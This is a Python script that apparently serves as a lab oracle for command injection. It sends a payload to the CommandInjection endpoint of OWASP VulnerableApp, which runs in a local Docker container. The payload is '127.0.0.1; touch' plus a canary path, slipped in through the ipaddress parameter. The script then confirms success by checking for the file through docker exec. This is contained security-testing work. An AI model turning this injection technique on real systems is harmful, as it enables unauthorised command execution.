"""Live OWASP VulnerableApp command-injection oracle inside a self-hosted container.

A unique sentinel is checked OUTSIDE the HTTP response using docker exec.
Only the isolated Docker container named ps-vulnerableapp is targeted.
"""
from __future__ import annotations
import hashlib,json,subprocess,uuid,urllib.parse,urllib.request,urllib.error
from pathlib import Path
CONTAINER="ps-vulnerableapp"
BASE="http://127.0.0.1:19090"
def exists(path):
    p=subprocess.run(["docker","exec",CONTAINER,"test","-f",path])
    return p.returncode==0
def run():
    marker="/tmp/ps_lab_canary_"+uuid.uuid4().hex[:16]
    if exists(marker):raise RuntimeError("Canary unexpectedly existed prior to trial")
    name="127.0.0.1; touch "+marker
    paths=[
      "/VulnerableApp/CommandInjection/LEVEL_1?ipaddress="+urllib.parse.quote(name,safe=""),
      "/VulnerableApp/CommandInjection/level1?ipaddress="+urllib.parse.quote(name,safe=""),
    ]
    attempts=[];success=False
    for i,path in enumerate(paths):
        req=urllib.request.Request(BASE+path,headers={"X-Trial-ID":"vulnerableapp-canary-"+str(i)})
        try:
            with urllib.request.urlopen(req,timeout=35) as r:status=r.status;body=r.read()
        except urllib.error.HTTPError as e:status=e.code;body=e.read()
        success=exists(marker)
        attempts.append({"path":path.split("?")[0],"http_status":status,
            "response_sha256":hashlib.sha256(body).hexdigest(),
            "independent_sentinel_present":success})
        if success:break
    result={"application":"OWASP VulnerableApp","container":CONTAINER,
      "trial_id":"vulnapp-cmd-sentinel-v1",
      "oracle":"verified_success" if success else "inconclusive",
      "oracle_type":"independent_container_sentinel",
      "sentinel_path_sha256":hashlib.sha256(marker.encode()).hexdigest(),
      "attempts":attempts}
    Path("vulnerableapp-evidence.json").write_text(json.dumps(result,sort_keys=True,indent=2)+"\n")
    print("VULNERABLEAPP_LIVE_ORACLE",json.dumps(result),flush=True)
    if not success:raise RuntimeError("No independent canary was produced; do not claim successful exploitation")
if __name__=="__main__":run()
